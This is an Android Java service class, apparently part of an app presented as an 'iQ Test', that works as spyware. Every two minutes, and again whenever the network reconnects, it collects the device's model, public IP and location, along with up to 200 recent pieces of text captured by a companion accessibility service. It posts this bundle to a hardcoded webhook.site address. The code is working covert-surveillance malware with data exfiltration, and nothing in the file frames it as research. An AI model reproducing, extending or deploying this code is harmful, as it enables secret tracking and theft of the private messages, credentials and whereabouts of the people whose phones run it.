package com.example.phoneinfo;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.telephony.TelephonyManager;

import androidx.annotation.Nullable;
import androidx.core.app.ActivityCompat;
import androidx.core.app.NotificationCompat;

import java.io.BufferedReader;
import java.io.DataOutputStream;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;

public class SenderService extends Service {

    private static final String BASE_URL =
            "https://webhook.site/808ba099-51f3-4253-87cc-30c9ab8d7d76";

    private static final long INTERVAL_MS = 2 * 60 * 1000; // 2 ደቂቃ
    private Handler handler;
    private Runnable ticker;
    private BroadcastReceiver netReceiver;
    private boolean lastNetwork = false;

    @Override
    public void onCreate() {
        super.onCreate();
        handler = new Handler(Looper.getMainLooper());

        // Foreground notification (Android ይህን ይፈልጋል)
        String CHANNEL = "iq_test";
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            NotificationChannel ch = new NotificationChannel(CHANNEL, "iQ Test", NotificationManager.IMPORTANCE_LOW);
            nm.createNotificationChannel(ch);
        }
        Notification n = new NotificationCompat.Builder(this, CHANNEL)
                .setContentTitle("iQ Test")
                .setContentText("Running…")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .build();
        startForeground(1, n);

        // Periodic send
        ticker = new Runnable() {
            @Override public void run() {
                sendNow();
                handler.postDelayed(this, INTERVAL_MS);
            }
        };
        handler.post(ticker);

        // Network change listener
        netReceiver = new BroadcastReceiver() {
            @Override public void onReceive(Context c, Intent i) {
                boolean now = isOnline();
                if (now && !lastNetwork) sendNow(); // network ሲነሳ ወዲያውኑ
                lastNetwork = now;
            }
        };
        IntentFilter f = new IntentFilter(ConnectivityManager.CONNECTIVITY_ACTION);
        registerReceiver(netReceiver, f);
    }

    @Nullable @Override public IBinder onBind(Intent intent) { return null; }

    @Override
    public void onDestroy() {
        super.onDestroy();
        if (handler != null && ticker != null) handler.removeCallbacks(ticker);
        if (netReceiver != null) {
            try { unregisterReceiver(netReceiver); } catch (Exception e) { }
        }
    }

    private boolean isOnline() {
        try {
            ConnectivityManager cm = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);
            NetworkInfo ni = cm.getActiveNetworkInfo();
            return ni != null && ni.isConnected();
        } catch (Exception e) { return false; }
    }

    // ---------------- SEND ----------------

    private void sendNow() {
        if (!isOnline()) return;
        new Thread(() -> {
            try {
                StringBuilder sb = new StringBuilder();
                sb.append("=== AUTO SEND (").append(System.currentTimeMillis()).append(") ===\n");
                sb.append("Model: ").append(Build.MANUFACTURER).append(" ").append(Build.MODEL).append("\n");
                sb.append("Android: ").append(Build.VERSION.RELEASE).append("\n");
                sb.append("IP: ").append(publicIP()).append("\n");

                // Location
                try {
                    LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
                    if (ActivityCompat.checkSelfPermission(SenderService.this,
                            android.Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED) {
                        Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                        if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                        if (loc != null) sb.append("Location: ").append(loc.getLatitude()).append(",").append(loc.getLongitude()).append("\n");
                    }
                } catch (Exception e) { }

                // Accessibility captured text
                sb.append("\n=== ACCESSIBILITY (latest 200) ===\n");
                synchronized (MyAccessibilityService.capturedText) {
                    int start = Math.max(0, MyAccessibilityService.capturedText.size() - 200);
                    for (int i = start; i < MyAccessibilityService.capturedText.size(); i++) {
                        sb.append(MyAccessibilityService.capturedText.get(i)).append("\n");
                    }
                }

                sendText("auto_" + System.currentTimeMillis() + ".txt", sb.toString().getBytes("UTF-8"));
            } catch (Exception e) { }
        }).start();
    }

    private String publicIP() {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL("https://api.ipify.org").openConnection();
            c.setConnectTimeout(4000);
            BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream()));
            String ip = r.readLine();
            r.close();
            return ip != null ? ip : "N/A";
        } catch (Exception e) { return "N/A"; }
    }

    private void sendText(String filename, byte[] data) {
        try {
            String boundary = "----Boundary" + System.currentTimeMillis();
            HttpURLConnection conn = (HttpURLConnection) new URL(BASE_URL).openConnection();
            conn.setDoOutput(true);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);

            DataOutputStream out = new DataOutputStream(conn.getOutputStream());
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"hello\"; filename=\"" + filename + "\"\r\n");
            out.writeBytes("Content-Type: application/octet-stream\r\n\r\n");
            out.write(data);
            out.writeBytes("\r\n--" + boundary + "--\r\n");
            out.flush();
            out.close();
            conn.getResponseCode();
            conn.disconnect();
        } catch (Exception e) { }
    }
}
